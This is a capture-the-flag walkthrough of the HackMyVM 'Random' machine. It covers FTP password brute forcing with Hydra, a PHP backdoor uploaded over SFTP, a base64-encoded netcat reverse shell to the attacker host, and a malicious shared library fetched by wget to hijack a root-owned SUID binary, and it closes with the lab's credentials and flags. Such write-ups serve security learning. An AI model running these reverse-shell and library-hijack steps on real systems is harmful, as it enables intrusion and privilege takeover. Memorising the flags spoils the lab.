+++
title = "Random - Walkthrough"
date = "2026-11-27"
author = "nvru"
description = "Walkthrough for the Random machine (Hard Linux)."
tags = [
  "ctf",
  "walkthrough",
  "linux",
  "ftp",
  "sftp",
  "nginx",
  "password-bruteforce",
  "file-upload",
  "reverse-shell",
  "suid",
  "shared-library-hijacking",
  "privilege-escalation",
  "hard"
]
draft = false
+++

## Overview

- **Platform:** HackMyVm
- **Difficulty:** Hard
- **OS:** Linux
- **Hostname:** `random.hmv`
- **Attacker IP:** `10.0.0.1`
- **Target Machine IP:** `10.0.0.6`

The objective was to enumerate the target, gain initial access by abusing FTP/SFTP permissions to upload a PHP backdoor, and escalate privileges by hijacking a custom shared library used by a root-owned SUID binary.

---

## Port Scanning

### Hosts Entry

```bash
echo "10.0.0.6 random.hmv" | sudo tee -a /etc/hosts
```

### RustScan

```bash
rustscan -a random.hmv -b 500 -- -sC -sV -A -oN nmap/init
```

### Results

```text
PORT   STATE SERVICE REASON  VERSION
21/tcp open  ftp     syn-ack vsftpd 3.0.3
| ftp-syst:
| STAT:
| FTP server status:
| Connected to ::ffff:10.0.0.1
| Logged in as ftp
| TYPE: ASCII
| No session bandwidth limit
| Session timeout in seconds is 300
| Control connection is plain text
| Data connections will be plain text
| At session startup, client count was 2
| vsFTPd 3.0.3 - secure, fast, stable
|_End of status
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_drwxr-xr-- 2 1001 33 4096 Oct 19 2020 html
22/tcp open  ssh     syn-ack OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey:
|   2048 09:0e:11:1f:72:0e:6c:10:18:55:1a:73:a5:4b:e5:64 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDLSgYLDfQbPEYlbJk0gqb+20RFg8gTuRcwH60QpS/cc0adqQGZixvMG6C82PlCKYkY8FITrKpuzWRy4U2FIFMmHqxdLf/63bCYURP4W/M0pgjG9nADli+kzhAcpcpvAfuCxSrAXyBLhYOXSCyHzH7+t0f6Yo3xcDvw+a3xoDQGJoGvus9Mtmquhy5+a6svNUdUwhqO04YnuvXIJc8vsJuKEpbuM1DTLIafNcZ8WbxrukbEZJI5waDlzfTxNY0vK5BGsCFyNB2io3vkZmpyXpi+wLVThahdMeOqVZA5YlUFNVqUEi/IzHbB58YtkAOLwO526FrLs8HiAlfwqNa0PCal
|   256 c0:9f:66:34:56:1d:16:4a:32:ad:25:0c:8b:a0:1b:5a (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBKCX9k1lfU5zOyr7/QGNFwdlTCWMCdX7jV7GnO9v4C3y79efEtPZv4PeuVrEatM6bdy1U4xVZKM8Fvls+fVYAtw=
|   256 4c:95:57:f4:38:a3:ce:ae:f0:e2:a6:d9:71:42:07:c5 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAINZ6OAWr1xkHzpp4wdSCAOdwflN1vXUg4/YlNvhEl1pN
80/tcp open  http    syn-ack nginx 1.14.2
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: nginx/1.14.2
| http-methods:
|_  Supported Methods: GET HEAD
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
```

Only three services were exposed:

- **21** - vsftpd with anonymous login
- **22** - OpenSSH
- **80** - nginx

---

## Enumeration

### FTP

Nmap showed that anonymous FTP authentication was enabled.

```bash
ftp anonymous@random.hmv
```

![Anonymous FTP](/images/hmv/random/01.png)

The only entry was an `html` directory, which could not be read from the anonymous session.

![FTP html directory](/images/hmv/random/02.png)

---

### HTTP

The web server was reachable, but the page only contained a message from **alan** to **eleanor**.

```text
#########################WARNING##########################

eleanor, i disabled your ssh access.

Take care.

-alan

##########################################################
```

![HTTP message](/images/hmv/random/03.png)

This disclosed two usernames: `alan` and `eleanor`.

I tried directory brute forcing:

```bash
ffuf -u http://random.hmv/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt \
  -e php,html,txt,js,bak,xml,py -c -ac -fw 7
```

![Directory brute force](/images/hmv/random/04.png)

Nothing useful was found.

---

### FTP Brute Force

The message said Eleanor's SSH access was disabled, but it did not say anything about FTP. I brute forced her FTP password with Hydra.

```bash
hydra -l eleanor -P /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt \
  ftp://random.hmv -t 10 -vvv
```

The password was recovered:

```text
eleanor:ladybug
```

![FTP brute force](/images/hmv/random/05.png)

---

## Initial Access

### FTP as eleanor

I logged in with the recovered credentials and could now read the `html` directory.

```bash
ftp eleanor@random.hmv
```

![FTP as eleanor](/images/hmv/random/06.png)

I tried uploading a reverse shell through FTP, but the upload failed.

![FTP upload failed](/images/hmv/random/07.png)

The `html` directory was owned by UID `1001`, likely `eleanor`, but the files inside were owned by `www-data`.

![Directory ownership](/images/hmv/random/08.png)

Checking `index.html` confirmed it was the same page shown on the website.

![index.html](/images/hmv/random/09.png)

SSH as `eleanor` returned:

```text
This service allows sftp connections only.
```

![SSH sftp only](/images/hmv/random/10.png)

This suggested that SFTP might apply different permissions than FTP, so I tried it instead.

```bash
sftp eleanor@random.hmv
```

The upload succeeded over SFTP.

![SFTP upload](/images/hmv/random/11.png)

The uploaded file was accessible through the web server.

![Uploaded file](/images/hmv/random/12.png)

---

### Reverse Shell

Using the uploaded PHP backdoor, I executed a netcat reverse shell from Penelope.

```bash
printf KHJtIC90bXAvXztta2ZpZm8gL3RtcC9fO2NhdCAvdG1wL178c2ggMj4mMXxuYyAxMC4wLjAuMSA5MDAxID4vdG1wL18pID4vZGV2L251bGwgMj4mMSAm | base64 -d | sh
```

![www-data shell](/images/hmv/random/13.png)

---

## Privilege Escalation

### www-data → eleanor

I switched to `eleanor` using the recovered FTP password.

```bash
su eleanor
# password: ladybug
```

![su eleanor](/images/hmv/random/14.png)

There was no `sudo` or `doas` on the machine.

![No sudo/doas](/images/hmv/random/15.png)

No interesting groups were configured.

```bash
id
groups
```

![Groups](/images/hmv/random/16.png)

Checking local accounts showed only `alan` and `eleanor`.

```bash
cat /etc/passwd | grep sh$
```

![Users](/images/hmv/random/17.png)

---

### SUID Binary

I searched for SUID binaries and found a custom one in Alan's home directory:

```bash
find / -type f -perm -4000 -ls 2>/dev/null
```

```text
/home/alan/random
```

![SUID binary](/images/hmv/random/18.png)

Before inspecting it, I checked `/home`. Eleanor's home contained the user flag and a note.

![Eleanor home](/images/hmv/random/19.png)

The note said:

```text
alan disabled my access via SSH but not my account.

He is a bad admin!

-eleanor
```

This meant Alan could still SSH into the machine.

![Note](/images/hmv/random/20.png)

Listing `/home/alan` showed the SUID binary and related files.

```bash
ls -al
```

```text
-rwsr-sr-x 1 root root 16832 Oct 19 2020 random
-rw-r--r-- 1 root root  1576 Oct 19 2020 rooter.o
-rw-r--r-- 1 root root    19 Oct 19 2020 root.h
-rw-r--r-- 1 alan alan   162 Oct 19 2020 note.txt
```

![Alan home](/images/hmv/random/21.png)

Running `strings` on the binary revealed a custom library and function name:

```text
librooter.so
makemeroort
Wrong number
```

![strings random](/images/hmv/random/22.png)

`root.h` declared the function:

```c
void makemeroort();
```

And `rooter.o` contained the stub message:

```text
SUCCESS! But I need to finish and implement this function
```

![root.h](/images/hmv/random/23.png)

![rooter.o strings](/images/hmv/random/24.png)

Checking the binary's dependencies showed that it loaded a non-standard library from `/lib`:

```bash
ldd random
```

```text
librooter.so => /lib/librooter.so
```

![ldd random](/images/hmv/random/25.png)

---

### Shared Library Hijacking

I wrote my own `librooter.so` implementing `makemeroort()` so that it would drop to a root shell.

```c
#include <stdio.h>
#include <unistd.h>

void
makemeroort (void)
{
    setgid (0);
    setuid (0);
    system ("/bin/bash -i");
}
```

![C source](/images/hmv/random/26.png)

I compiled it as a shared library:

```bash
gcc -shared root.c -o librooter.so -fPIC
```

![Compile library](/images/hmv/random/27.png)

I hosted the library on my machine, downloaded it into `/lib` on the target, and ran the SUID binary repeatedly until the expected random number was accepted.

```bash
wget http://10.0.0.1:8000/librooter.so -O /lib/librooter.so
/home/alan/random 1
```

After several attempts, the hijacked function executed and provided a root shell.

![Root shell](/images/hmv/random/28.png)

![Root verification](/images/hmv/random/29.png)

---

## Credentials

```text
eleanor:ladybug
```

---

## Flags

```text
user:ihevathapowah
root:howiarrivedhere
```
